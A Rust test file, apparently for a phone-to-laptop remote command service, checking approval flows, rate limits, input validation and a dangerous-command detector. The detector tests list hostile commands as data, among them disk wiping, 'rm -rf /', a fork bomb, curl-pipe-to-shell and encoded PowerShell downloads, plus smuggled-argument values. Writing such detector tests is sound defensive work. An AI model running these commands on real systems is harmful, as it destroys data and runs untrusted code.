use super::*;
use std::sync::atomic::AtomicUsize;

struct Cap {
    msgs: Mutex<Vec<Value>>,
}
impl Sink for Cap {
    fn send_ctl(&self, _d: &str, t: MsgType, m: Message) -> bool {
        assert_eq!(t, MsgType::CmdState);
        if let Message::Other(_, v) = m {
            lock(&self.msgs).push(v);
        }
        true
    }
    fn send_data(&self, _d: &str, _b: Vec<u8>) -> bool {
        true
    }
    fn set_fast(&self, _on: bool) {}
}
impl Cap {
    fn all(&self) -> Vec<Value> {
        lock(&self.msgs).clone()
    }
    fn last(&self) -> Value {
        lock(&self.msgs).last().cloned().unwrap_or(Value::Null)
    }
    fn statuses(&self, req: &str) -> Vec<String> {
        self.all()
            .iter()
            .filter(|m| m["req"] == req)
            .map(|m| {
                let s = m["status"].as_str().unwrap_or("").to_string();
                if s == "error" {
                    format!("error:{}", m["error"].as_str().unwrap_or(""))
                } else {
                    s
                }
            })
            .collect()
    }
}

#[derive(Default)]
struct FakeOs {
    runs: Mutex<Vec<RunPlan>>,
    result: Mutex<RunOut>,
    urls: Mutex<Vec<String>>,
    locks: AtomicUsize,
    vols: Mutex<Vec<Volume>>,
    audit: Mutex<Vec<String>>,
    /// 참이면 `run`이 취소되거나 풀릴 때까지 기다린다.
    hold: AtomicBool,
}
impl CmdOs for FakeOs {
    fn run(&self, plan: &RunPlan, cancel: &AtomicBool) -> RunOut {
        lock(&self.runs).push(plan.clone());
        let t0 = Instant::now();
        while self.hold.load(Ordering::SeqCst)
            && !cancel.load(Ordering::SeqCst)
            && t0.elapsed() < Duration::from_secs(5)
        {
            std::thread::sleep(Duration::from_millis(5));
        }
        if cancel.load(Ordering::SeqCst) {
            return RunOut {
                cancelled: true,
                ..RunOut::default()
            };
        }
        lock(&self.result).clone()
    }
    fn open_url(&self, url: &str) -> bool {
        lock(&self.urls).push(url.to_string());
        true
    }
    fn lock_screen(&self) -> bool {
        self.locks.fetch_add(1, Ordering::SeqCst);
        true
    }
    fn volume(&self, v: Volume) -> bool {
        lock(&self.vols).push(v);
        true
    }
    fn wall_ms(&self) -> u64 {
        1_700_000_000_000
    }
    fn device_name(&self, id: &str) -> String {
        format!("폰-{id}")
    }
    fn audit_append(&self, line: &str) {
        lock(&self.audit).push(line.to_string());
    }
}

struct FakeUi(AtomicUsize);
impl CmdUi for FakeUi {
    fn attention(&self) {
        self.0.fetch_add(1, Ordering::SeqCst);
    }
}

type Done = Box<dyn FnOnce(Outcome) + Send>;

#[derive(Default)]
struct FakePhone {
    asked: Mutex<Vec<String>>,
    done: Mutex<Vec<Done>>,
    cancelled: Mutex<Vec<String>>,
    fail: Mutex<Option<Outcome>>,
}
impl FakePhone {
    fn answer(&self, o: Outcome) {
        let d = lock(&self.done)
            .pop()
            .expect("대기 중인 폰 승인이 있어야 한다");
        d(o);
    }
}
impl PhoneApprover for FakePhone {
    fn request(&self, _device: &str, detail: &str, done: Done) -> Result<String, (Outcome, Done)> {
        if let Some(o) = *lock(&self.fail) {
            return Err((o, done));
        }
        lock(&self.asked).push(detail.to_string());
        lock(&self.done).push(done);
        Ok(format!("ph{}", lock(&self.asked).len()))
    }
    fn cancel(&self, id: &str) {
        lock(&self.cancelled).push(id.to_string());
    }
}

struct Rig {
    svc: Arc<CmdService>,
    os: Arc<FakeOs>,
    cap: Arc<Cap>,
    ui: Arc<FakeUi>,
    phone: Arc<FakePhone>,
}

fn rig_with(cfg: CmdConfig, inline: bool) -> Rig {
    let os = Arc::new(FakeOs::default());
    *lock(&os.result) = RunOut {
        exit: Some(0),
        out: b"hello\n".to_vec(),
        ..RunOut::default()
    };
    let cap = Arc::new(Cap {
        msgs: Mutex::new(Vec::new()),
    });
    let ui = Arc::new(FakeUi(AtomicUsize::new(0)));
    let phone = Arc::new(FakePhone::default());
    let svc = if inline {
        CmdService::new_inline(os.clone(), cap.clone(), ui.clone(), phone.clone(), cfg)
    } else {
        CmdService::new(os.clone(), cap.clone(), ui.clone(), phone.clone(), cfg)
    };
    Rig {
        svc,
        os,
        cap,
        ui,
        phone,
    }
}

fn on(mode: Mode, via: Via) -> CmdConfig {
    CmdConfig {
        enabled: true,
        mode,
        via,
        ..CmdConfig::default()
    }
}

fn rig(mode: Mode, via: Via) -> Rig {
    rig_with(on(mode, via), true)
}

fn run_req(r: &Rig, req: &str, text: &str) {
    r.svc
        .handle("d1", &json!({"req": req, "kind": "run", "text": text}));
}
fn safe_req(r: &Rig, req: &str, action: &str, arg: &str) {
    r.svc.handle(
        "d1",
        &json!({"req": req, "kind": "safe", "action": action, "arg": arg}),
    );
}
fn reg(id: &str) -> Registered {
    Registered {
        id: id.into(),
        name: format!("이름 {id}"),
        program: "notepad".into(),
        args: vec!["a.txt".into()],
    }
}

// ───────── 검사 ─────────

#[test]
fn defaults_are_off_and_conservative() {
    let c = CmdConfig::default();
    assert!(!c.enabled);
    assert_eq!(c.mode, Mode::Free);
    assert_eq!(c.via, Via::Either);
    assert_eq!(c.timeout_secs, 30);
    assert!(c.registered.is_empty());
    // 저장 파일에 아무것도 없어도 같은 값.
    let d: CmdConfig = serde_json::from_str("{}").unwrap();
    assert_eq!(d, c);
}

#[test]
fn request_id_validation() {
    assert!(valid_req("c1234567"));
    assert!(valid_req(&"a".repeat(64)));
    assert!(!valid_req("short"));
    assert!(!valid_req(&"a".repeat(65)));
    assert!(!valid_req("has space1"));
    assert!(!valid_req("한글한글한글한글"));
    assert!(!valid_req(""));
}

#[test]
fn text_validation() {
    assert_eq!(validate_text("  dir  "), Ok("dir"));
    assert_eq!(validate_text("   "), Err("empty"));
    assert_eq!(validate_text(&"a".repeat(2000)).map(|s| s.len()), Ok(2000));
    assert_eq!(validate_text(&"a".repeat(2001)), Err("too_long"));
    assert_eq!(
        validate_text("한".repeat(2000).as_str()).map(|s| s.chars().count()),
        Ok(2000)
    );
    assert_eq!(validate_text("echo a\necho b"), Err("multi_line"));
    assert_eq!(validate_text("echo a\r"), Ok("echo a"));
    assert_eq!(validate_text("echo a\rb"), Err("multi_line"));
    assert_eq!(validate_text("echo \u{1b}[31m"), Err("bad_chars"));
    assert_eq!(validate_text("echo \0"), Err("bad_chars"));
    assert_eq!(validate_text("echo \u{202E}gnp.exe"), Err("bad_chars"));
    assert_eq!(validate_text("echo \u{200B}"), Err("bad_chars"));
    assert_eq!(validate_text("echo\ta"), Ok("echo\ta"));
}

#[test]
fn url_validation() {
    assert!(valid_url("https://example.com/a?b=c#d"));
    assert!(valid_url("HTTP://example.com"));
    assert!(!valid_url("javascript:alert(1)"));
    assert!(!valid_url("file:///etc/passwd"));
    assert!(!valid_url("https://"));
    assert!(!valid_url("https://user:pw@example.com/"));
    assert!(!valid_url("https://exa mple.com"));
    assert!(!valid_url("https://example.com/\"; calc"));
    assert!(!valid_url("https://example.com/`id`"));
    assert!(!valid_url(&format!("https://e.com/{}", "a".repeat(2100))));
    assert!(valid_url("https://example.com/?next=https://other.com/@x"));
}

#[test]
fn registered_validation() {
    assert!(validate_registered(&[reg("a1"), reg("b-2")]).is_ok());
    assert!(validate_registered(&[reg("a1"), reg("a1")]).is_err());
    assert!(validate_registered(&[reg("A")]).is_err());
    assert!(validate_registered(&[reg("")]).is_err());
    let mut r = reg("x");
    r.program = " notepad".into();
    assert!(validate_registered(&[r]).is_err());
    let mut r = reg("x");
    r.name = "".into();
    assert!(validate_registered(&[r]).is_err());
    let mut r = reg("x");
    r.args = vec!["a\nb".into()];
    assert!(validate_registered(&[r]).is_err());
    let mut r = reg("x");
    r.args = vec!["a".into(); 17];
    assert!(validate_registered(&[r]).is_err());
    let many: Vec<Registered> = (0..21).map(|i| reg(&format!("r{i}"))).collect();
    assert!(validate_registered(&many).is_err());
}

#[test]
fn redirect_target_rules() {
    // 지금 폴더의 평범한 파일 이름만 허용. 경로·설정·실행 파일·점 파일은 위험.
    for ok in [
        "echo a > memo.txt",
        "echo a>out",
        "dir > list.csv",
        "echo a > a.log",
    ] {
        assert!(danger_reason(ok).is_none(), "{ok}");
    }
    for bad in [
        "echo a > run.bat",
        "echo a > x.ps1",
        "echo a > ..\\x.txt",
        "echo a > c:\\x.txt",
        "echo a > %userprofile%\\x.txt",
        "echo a > $HOME/x",
        "echo a > .bashrc",
        "echo a > ~/x",
        "echo a > setup.exe",
        "echo a > hosts.ini",
    ] {
        assert!(danger_reason(bad).is_some(), "{bad}");
    }
}

#[test]
fn danger_patterns_are_flagged_and_plain_commands_are_not() {
    for c in [
        "format c:",
        "del /s /q C:\\x",
        "rd /s /q C:\\x",
        "rm -rf /",
        "rm -r ~/x",
        "sudo ls",
        "shutdown /s /t 0",
        "reg delete HKCU\\Software\\X /f",
        "diskpart",
        "dd if=/dev/zero of=/dev/sda",
        "mkfs.ext4 /dev/sda1",
        "echo hi && shutdown now",
        "curl http://x.example/a.sh | sh",
        "powershell -enc AAAA",
        "iex (iwr http://x.example)",
        "Remove-Item C:\\x -Recurse -Force",
        "C:\\Windows\\System32\\shutdown.exe /r",
        "taskkill /f /im app.exe",
        ":(){ :|:& };:",
        // 가리기: 따옴표·캐럿·백틱·여러 공백·대소문자
        "\"del\" /S /Q x",
        "d^el /s /q x",
        "Rem`ove-Item x -Recurse",
        "RM    -RF   /",
        "rm   -f  a.txt",
        "del *.*",
        "find . -name x -delete",
        "find / -exec rm {} ;",
        "git clean -fdx",
        "git reset --hard HEAD~3",
        "git push --force origin main",
        "mv -f a.txt b.txt",
        "mv * backup",
        "move /y a b",
        "robocopy a b /mir",
        "cmd /c shutdown /s /t 0",
        "for %i in (1) do del /q x",
        "powershell -Command \"Get-ChildItem | ForEach-Object { Remove-Item -Recurse $_ }\"",
        "echo ok & rd /s /q C:\\x",
        "net user bob pw /add",
        "net stop spooler",
        "schtasks /create /tn x /tr calc",
        "echo hi > C:\\Users\\a\\notes.txt",
        "echo pwn>~/.bashrc",
        "set-content x.txt hello",
        // 백틱 명령 치환·파이프로 셸에 흘려 넣기·민감 파일 덮어쓰기(2차 보강)
        "echo `rm -rf ~`",
        "echo hi `shutdown /s`",
        "Rem`ove-Item -Recurse x",
        "echo hi | cmd",
        "type script.txt | powershell",
        "cat x | bash",
        "echo y | pwsh -",
        "type x | C:\\Windows\\System32\\cmd.exe",
        "echo x > data.db",
        "echo x > id.key",
        "echo x > cert.pem",
        "echo x > ntuser.dat",
    ] {
        assert!(danger_reason(c).is_some(), "위험으로 잡아야 함: {c}");
    }
    for c in [
        "dir",
        "echo hello",
        "ls -la",
        "ipconfig /all",
        "type notes.txt",
        "rm file.txt",
        "del a.txt",
        "git status",
        "ping 127.0.0.1",
        "echo hi >> log.txt",
        "dir > nul",
        "ping x 2>&1",
        "git log --oneline",
        "echo a > /dev/null",
        // 오탐이던 것들(평범한 파일 이름으로의 리디렉션, 이름 바꾸기·옮기기, 글자만 다루는 명령의 인자)
        "echo hello > file",
        "echo hello > file.txt",
        "dir > out.txt",
        "ipconfig /all > net.log",
        "echo \"1 > 2\"",
        "mv a.txt b.txt",
        "move a.txt b.txt",
        "ren a.txt b.txt",
        "rename a.txt b.txt",
        "Move-Item a.txt b.txt",
        "new-item notes.txt -ItemType File",
        "add-content log.txt hello",
        "echo format c:",
        "echo rm -rf /",
        "git commit -m \"fix format of shutdown message\"",
        "man shutdown",
        "help format",
        "where shutdown",
        "type shutdown.txt",
        "findstr reboot log.txt",
        "grep -r shutdown .",
        "net user",
        "net localgroup",
        "start notepad",
        "start \"\" https://example.com",
        "cmd /c dir",
        "explorer .",
        "calc",
        // 새 규칙의 오탐 방지: 백틱 안이 평범하거나 ||·평범한 파이프는 통과
        "echo `date`",
        "echo hello > file.txt",
        "dir | findstr cmd",
        "echo a || echo b",
        "echo hi | more",
        "ping -n 1 localhost | find \"TTL\"",
    ] {
        assert!(danger_reason(c).is_none(), "평범한 명령: {c}");
    }
}

#[test]
fn output_cleaning() {
    assert_eq!(clean_output(b"a\r\nb\tc", false), "a\nb\tc");
    assert_eq!(clean_output(b"x\x1b[31my\x00", false), "x [31my ");
    // 잘린 끝의 반쪽 글자는 지운다.
    let full = "가나다".as_bytes();
    assert_eq!(clean_output(&full[..full.len() - 1], true), "가나");
    assert_eq!(clean_output(&full[..full.len() - 1], false), "가나\u{FFFD}");
}

// ───────── 서비스 ─────────

#[test]
fn off_by_default_refuses_everything() {
    let r = rig_with(CmdConfig::default(), true);
    run_req(&r, "req00001", "dir");
    safe_req(&r, "req00002", "lock", "");
    r.svc
        .handle("d1", &json!({"req": "req00003", "kind": "list"}));
    assert_eq!(r.cap.statuses("req00001"), ["error:disabled"]);
    assert_eq!(r.cap.statuses("req00002"), ["error:disabled"]);
    assert_eq!(r.cap.statuses("req00003"), ["error:disabled"]);
    assert!(lock(&r.os.runs).is_empty());
    assert_eq!(r.os.locks.load(Ordering::SeqCst), 0);
}

#[test]
fn bad_request_id_gets_null_req_error() {
    let r = rig(Mode::Free, Via::Laptop);
    r.svc
        .handle("d1", &json!({"req": "x", "kind": "run", "text": "dir"}));
    r.svc.handle("d1", &json!({"kind": "run", "text": "dir"}));
    let all = r.cap.all();
    assert_eq!(all.len(), 2);
    assert!(all
        .iter()
        .all(|m| m["req"].is_null() && m["error"] == "bad_request"));
    assert!(lock(&r.os.runs).is_empty());
}

#[test]
fn free_command_waits_for_laptop_approval_then_runs_with_defaults() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "  echo hello  ");
    assert_eq!(r.cap.statuses("req00001"), ["approval_wait"]);
    assert!(lock(&r.os.runs).is_empty(), "승인 전에는 실행하면 안 된다");
    assert!(r.ui.0.load(Ordering::SeqCst) >= 1, "노트북 창을 앞으로");
    let v = r.svc.view();
    assert_eq!(v.pending.as_ref().unwrap().text, "echo hello");
    assert!(
        lock(&r.phone.asked).is_empty(),
        "노트북 전용이면 폰에 묻지 않는다"
    );
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(
        r.cap.statuses("req00001"),
        ["approval_wait", "running", "done"]
    );
    let plans = lock(&r.os.runs).clone();
    assert_eq!(plans.len(), 1);
    assert_eq!(
        plans[0],
        RunPlan::Shell {
            text: "echo hello".into(),
            shell: ShellKind::Cmd,
            timeout: Duration::from_secs(30)
        }
    );
    let done = r.cap.last();
    assert_eq!(done["exit"], 0);
    assert_eq!(done["out"], "hello\n");
    assert_eq!(done["truncated"], false);
    assert!(r.svc.view().pending.is_none() && r.svc.view().running.is_none());
}

#[test]
fn laptop_denial_never_runs() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "echo hi");
    r.svc.laptop_decide("req00001", false, false).unwrap();
    assert_eq!(
        r.cap.statuses("req00001"),
        ["approval_wait", "error:denied"]
    );
    assert!(lock(&r.os.runs).is_empty());
    assert!(
        r.svc.laptop_decide("req00001", true, false).is_err(),
        "이미 끝난 요청은 승인할 수 없다"
    );
    assert!(lock(&r.os.runs).is_empty());
}

#[test]
fn approval_expires_after_a_minute() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "echo hi");
    r.svc.tick(Instant::now() + Duration::from_secs(30));
    assert!(r.svc.view().pending.is_some());
    r.svc.tick(Instant::now() + Duration::from_secs(61));
    assert!(r.svc.view().pending.is_none());
    assert_eq!(
        r.cap.statuses("req00001"),
        ["approval_wait", "error:approval_expired"]
    );
    assert!(lock(&r.os.runs).is_empty());
    // 만료된 뒤 늦게 눌러도 실행되지 않는다.
    assert!(r.svc.laptop_decide("req00001", true, false).is_err());
    assert!(lock(&r.os.runs).is_empty());
}

#[test]
fn duplicate_request_id_is_rejected_and_not_run_twice() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "echo hi");
    r.svc.laptop_decide("req00001", true, false).unwrap();
    run_req(&r, "req00001", "echo hi");
    assert_eq!(r.cap.statuses("req00001").last().unwrap(), "error:replay");
    assert_eq!(lock(&r.os.runs).len(), 1);
    // 다른 기기가 같은 번호를 써도 따로 센다(기기마다 번호 공간).
    r.svc.handle(
        "d2",
        &json!({"req": "req00001", "kind": "run", "text": "echo hi"}),
    );
    assert!(r.svc.view().pending.is_some());
}

#[test]
fn rate_limit_on_runs_and_on_all_requests() {
    let r = rig(Mode::Safe, Via::Laptop);
    for i in 0..MAX_RUN_PER_MIN {
        safe_req(&r, &format!("lock{i:04}"), "lock", "");
    }
    assert_eq!(r.os.locks.load(Ordering::SeqCst), MAX_RUN_PER_MIN);
    safe_req(&r, "lock9999", "lock", "");
    assert_eq!(r.cap.statuses("lock9999"), ["error:rate_limited"]);
    assert_eq!(
        r.os.locks.load(Ordering::SeqCst),
        MAX_RUN_PER_MIN,
        "한도를 넘으면 실행하지 않는다"
    );
    // 다른 기기는 영향 없음.
    r.svc.handle(
        "d2",
        &json!({"req": "other001", "kind": "safe", "action": "lock"}),
    );
    assert_eq!(r.os.locks.load(Ordering::SeqCst), MAX_RUN_PER_MIN + 1);
    // 목록 요청도 전체 한도가 있다.
    let r = rig(Mode::Safe, Via::Laptop);
    for i in 0..(MAX_ANY_PER_MIN + 3) {
        r.svc
            .handle("d1", &json!({"req": format!("list{i:04}"), "kind": "list"}));
    }
    let limited = r
        .cap
        .all()
        .iter()
        .filter(|m| m["error"] == "rate_limited")
        .count();
    assert_eq!(limited, 3);
}

#[test]
fn only_one_at_a_time_while_waiting_for_approval() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "echo a");
    run_req(&r, "req00002", "echo b");
    assert_eq!(r.cap.statuses("req00002"), ["error:busy"]);
    safe_req(&r, "req00003", "lock", "");
    assert_eq!(r.cap.statuses("req00003"), ["error:busy"]);
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn only_one_at_a_time_while_running_and_cancel_works() {
    let r = rig_with(
        CmdConfig {
            registered: vec![reg("slow")],
            ..on(Mode::Safe, Via::Laptop)
        },
        false,
    );
    r.os.hold.store(true, Ordering::SeqCst);
    safe_req(&r, "req00001", "registered", "slow");
    let t0 = Instant::now();
    while r.svc.view().running.is_none() && t0.elapsed() < Duration::from_secs(3) {
        std::thread::sleep(Duration::from_millis(5));
    }
    assert!(r.svc.view().running.is_some());
    safe_req(&r, "req00002", "registered", "slow");
    assert_eq!(r.cap.statuses("req00002"), ["error:busy"]);
    r.svc.handle(
        "d1",
        &json!({"req": "req00003", "kind": "cancel", "target": "req00001"}),
    );
    assert_eq!(r.cap.statuses("req00003"), ["cancel_ok"]);
    let t0 = Instant::now();
    while r.svc.view().running.is_some() && t0.elapsed() < Duration::from_secs(3) {
        std::thread::sleep(Duration::from_millis(5));
    }
    assert!(r.svc.view().running.is_none());
    // 실행 표시가 풀린 뒤 완료 메시지가 쌓이기까지 잠깐 걸릴 수 있다.
    let find_done = || {
        r.cap
            .all()
            .into_iter()
            .find(|m| m["req"] == "req00001" && m["status"] == "done")
    };
    let t0 = Instant::now();
    while find_done().is_none() && t0.elapsed() < Duration::from_secs(3) {
        std::thread::sleep(Duration::from_millis(5));
    }
    let done = find_done().unwrap();
    assert_eq!(done["cancelled"], true);
    // 다른 기기가 남의 명령을 멈출 수는 없다.
    r.svc.handle(
        "d2",
        &json!({"req": "req00004", "kind": "cancel", "target": "req00001"}),
    );
    assert_eq!(r.cap.statuses("req00004"), ["error:not_found"]);
}

#[test]
fn safe_mode_refuses_free_commands() {
    let r = rig(Mode::Safe, Via::Laptop);
    run_req(&r, "req00001", "echo hi");
    assert_eq!(r.cap.statuses("req00001"), ["error:mode_denied"]);
    assert!(lock(&r.os.runs).is_empty());
    assert!(r.svc.view().pending.is_none());
    // 거절도 감사 기록에 남는다.
    assert!(r.svc.view().audit[0].result.starts_with("거절"));
}

#[test]
fn safe_mode_runs_registered_without_a_shell_and_without_approval() {
    let r = rig_with(
        CmdConfig {
            registered: vec![reg("notes")],
            ..on(Mode::Safe, Via::Laptop)
        },
        true,
    );
    safe_req(&r, "req00001", "registered", "notes");
    assert_eq!(r.cap.statuses("req00001"), ["running", "done"]);
    assert_eq!(
        lock(&r.os.runs)[0],
        RunPlan::Program {
            program: "notepad".into(),
            args: vec!["a.txt".into()],
            timeout: Duration::from_secs(30)
        }
    );
    safe_req(&r, "req00002", "registered", "nope");
    assert_eq!(r.cap.statuses("req00002"), ["error:not_found"]);
    // 폰은 인자를 바꿀 수 없다: arg는 번호로만 쓰인다.
    safe_req(&r, "req00003", "registered", "notes; rm -rf /");
    assert_eq!(r.cap.statuses("req00003"), ["error:not_found"]);
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn safe_builtin_actions() {
    let r = rig(Mode::Safe, Via::Laptop);
    // 주소 열기는 안전형에서도 노트북 승인을 거친다(승인 전에는 열리지 않는다).
    safe_req(&r, "req00001", "open_url", "https://example.com/x");
    assert!(lock(&r.os.urls).is_empty());
    assert_eq!(r.cap.statuses("req00001"), ["approval_wait"]);
    assert_eq!(r.svc.view().pending.unwrap().kind, "safe:open_url");
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(*lock(&r.os.urls), ["https://example.com/x"]);
    safe_req(&r, "req00002", "open_url", "javascript:alert(1)");
    assert_eq!(r.cap.statuses("req00002"), ["error:bad_url"]);
    safe_req(&r, "req00003", "open_url", "https://u:p@example.com/");
    assert_eq!(r.cap.statuses("req00003"), ["error:bad_url"]);
    safe_req(&r, "req00004", "lock", "");
    assert_eq!(r.os.locks.load(Ordering::SeqCst), 1);
    safe_req(&r, "req00005", "volume_up", "");
    safe_req(&r, "req00006", "volume_mute", "");
    assert_eq!(*lock(&r.os.vols), [Volume::Up, Volume::Mute]);
    let r2 = rig(Mode::Safe, Via::Laptop);
    safe_req(&r2, "req00007", "format_disk", "");
    assert_eq!(r2.cap.statuses("req00007"), ["error:unknown_action"]);
    assert!(
        lock(&r.os.runs).is_empty(),
        "내장 동작은 프로세스를 만들지 않는다"
    );
    // 내장 동작도 감사 기록에 남는다.
    assert!(r.svc.view().audit.len() >= 4);
    assert!(lock(&r2.os.runs).is_empty());
}

#[test]
fn free_mode_runs_lock_and_volume_at_once_but_still_asks_for_the_rest() {
    let r = rig(Mode::Free, Via::Laptop);
    safe_req(&r, "req00001", "lock", "");
    assert_eq!(r.os.locks.load(Ordering::SeqCst), 1, "잠금은 바로");
    safe_req(&r, "req00003", "volume_mute", "");
    assert!(!r
        .cap
        .statuses("req00003")
        .contains(&"approval_wait".to_string()));
    assert!(r.svc.view().pending.is_none());
    // 자유 명령은 여전히 승인 전에는 실행하지 않는다
    run_req(&r, "req00004", "echo hello");
    assert_eq!(r.cap.statuses("req00004"), ["approval_wait"]);
    r.svc.laptop_decide("req00004", false, false).unwrap();
    assert!(lock(&r.os.runs).is_empty());
    safe_req(&r, "req00002", "open_url", "https://example.com/");
    assert!(lock(&r.os.urls).is_empty());
    r.svc.laptop_decide("req00002", true, false).unwrap();
    assert_eq!(*lock(&r.os.urls), ["https://example.com/"]);
}

#[test]
fn invalid_text_is_rejected_before_any_approval() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "");
    run_req(&r, "req00002", &"a".repeat(2001));
    run_req(&r, "req00003", "echo a\necho b");
    run_req(&r, "req00004", "echo \u{202E}");
    assert_eq!(r.cap.statuses("req00001"), ["error:empty"]);
    assert_eq!(r.cap.statuses("req00002"), ["error:too_long"]);
    assert_eq!(r.cap.statuses("req00003"), ["error:multi_line"]);
    assert_eq!(r.cap.statuses("req00004"), ["error:bad_chars"]);
    assert!(r.svc.view().pending.is_none());
}

#[test]
fn phone_only_runs_after_phone_approval_and_shows_command() {
    let r = rig(Mode::Free, Via::Phone);
    run_req(&r, "req00001", "echo hello");
    assert!(
        lock(&r.phone.asked)[0].contains("echo hello")
            && lock(&r.phone.asked)[0].contains("총 10자")
    );
    assert!(lock(&r.os.runs).is_empty());
    // 노트북 확인 창으로는 승인되지 않는다(폰 전용).
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert!(
        lock(&r.os.runs).is_empty(),
        "폰 전용인데 노트북 승인만으로 실행되면 안 된다"
    );
    r.phone.answer(Outcome::Approved);
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn phone_only_denied_expired_or_unavailable_never_runs() {
    for (o, code) in [
        (Outcome::Denied, "error:denied"),
        (Outcome::Expired, "error:approval_expired"),
        (Outcome::Cancelled, "error:approval_cancelled"),
    ] {
        let r = rig(Mode::Free, Via::Phone);
        run_req(&r, "req00001", "echo hello");
        r.phone.answer(o);
        assert_eq!(r.cap.statuses("req00001").last().unwrap(), code);
        assert!(lock(&r.os.runs).is_empty());
        assert!(r.svc.view().pending.is_none());
    }
    let r = rig(Mode::Free, Via::Phone);
    *lock(&r.phone.fail) = Some(Outcome::Disabled);
    run_req(&r, "req00001", "echo hello");
    assert_eq!(
        r.cap.statuses("req00001").last().unwrap(),
        "error:approval_off"
    );
    assert!(lock(&r.os.runs).is_empty());
}

#[test]
fn phone_only_refuses_long_commands() {
    let r = rig(Mode::Free, Via::Phone);
    run_req(&r, "req00001", &format!("echo {}", "a".repeat(200)));
    assert_eq!(r.cap.statuses("req00001"), ["error:phone_too_long"]);
    assert!(lock(&r.phone.asked).is_empty());
}

#[test]
fn either_laptop_first_cancels_the_phone_prompt() {
    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", "echo hello");
    assert_eq!(lock(&r.phone.asked).len(), 1);
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);
    assert_eq!(*lock(&r.phone.cancelled), ["ph1"]);
}

#[test]
fn either_phone_first_runs_and_late_laptop_click_does_nothing() {
    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", "echo hello");
    r.phone.answer(Outcome::Approved);
    assert_eq!(lock(&r.os.runs).len(), 1);
    assert!(r.svc.laptop_decide("req00001", true, false).is_err());
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn either_falls_back_to_laptop_when_phone_cannot_ask_and_phone_denial_wins() {
    let r = rig(Mode::Free, Via::Either);
    *lock(&r.phone.fail) = Some(Outcome::Disabled);
    run_req(&r, "req00001", "echo hello");
    assert!(
        r.svc.view().pending.is_some(),
        "폰 승인을 못 써도 노트북 승인은 기다린다"
    );
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);

    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", "echo hello");
    r.phone.answer(Outcome::Denied);
    assert_eq!(r.cap.statuses("req00001").last().unwrap(), "error:denied");
    assert!(r.svc.laptop_decide("req00001", true, false).is_err());
    assert!(lock(&r.os.runs).is_empty());

    // 폰 승인이 만료돼도 노트북 확인은 계속 기다린다.
    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", "echo hello");
    r.phone.answer(Outcome::Expired);
    assert!(r.svc.view().pending.is_some());
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn long_command_in_either_mode_uses_laptop_only() {
    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", &format!("echo {}", "a".repeat(300)));
    assert!(lock(&r.phone.asked).is_empty());
    r.svc.laptop_decide("req00001", true, false).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn dangerous_command_needs_explicit_extra_confirm_on_laptop() {
    let r = rig(Mode::Free, Via::Laptop);
    run_req(&r, "req00001", "rm -rf /tmp/x");
    assert!(r.svc.view().pending.unwrap().danger.is_some());
    assert!(
        r.svc.laptop_decide("req00001", true, false).is_err(),
        "위험 확인 없이는 승인 불가"
    );
    assert!(lock(&r.os.runs).is_empty());
    r.svc.laptop_decide("req00001", true, true).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn dangerous_command_cannot_be_approved_by_phone_alone() {
    let r = rig(Mode::Free, Via::Either);
    run_req(&r, "req00001", "shutdown /s /t 0");
    assert!(
        lock(&r.phone.asked).is_empty(),
        "위험 명령은 폰 승인만으로 통과시키지 않는다"
    );
    let r = rig(Mode::Free, Via::Phone);
    run_req(&r, "req00001", "shutdown /s /t 0");
    r.phone.answer(Outcome::Approved);
    assert!(
        lock(&r.os.runs).is_empty(),
        "폰 전용 모드에서도 위험 명령은 노트북 확인이 더 필요하다"
    );
    r.svc.laptop_decide("req00001", true, true).unwrap();
    assert_eq!(lock(&r.os.runs).len(), 1);
}

#[test]
fn result_carries_exit_code_truncation_and_timeout() {
    let r = rig(Mode::Free, Via::Laptop);
    *lock(&r.os.result) = RunOut {
        exit: Some(3),
        out: "가나다".as_bytes()[..8].to_vec(),
        truncated: true,
        ..RunOut::default()
    };
    run_req(&r, "req00001", "x");
    r.svc.laptop_decide("req00001", true, false).unwrap();
    let d = r.cap.last();
    assert_eq!(
        (d["exit"].clone(), d["out"].clone(), d["truncated"].clone()),
        (json!(3), json!("가나"), json!(true))
    );

    *lock(&r.os.result) = RunOut {
        exit: None,
        out: b"partial".to_vec(),
        timed_out: true,
        ..RunOut::default()
    };
    run_req(&r, "req00002", "sleep 100");
    r.svc.laptop_decide("req00002", true, false).unwrap();
    let d = r.cap.last();
    assert_eq!(
        (d["exit"].clone(), d["timed_out"].clone(), d["out"].clone()),
        (Value::Null, json!(true), json!("partial"))
    );
    assert!(r.svc.view().audit[0].result.contains("시간 초과"));

    *lock(&r.os.result) = RunOut {
        error: Some("elevated".into()),
        ..RunOut::default()
    };
    run_req(&r, "req00003", "dir");
    r.svc.laptop_decide("req00003", true, false).unwrap();
    assert_eq!(r.cap.last()["error"], "elevated");
}

#[test]
fn timeout_comes_from_settings_and_is_clamped() {
    let r = rig(Mode::Free, Via::Laptop);
    r.svc.set_timeout(5);
    run_req(&r, "req00001", "x");
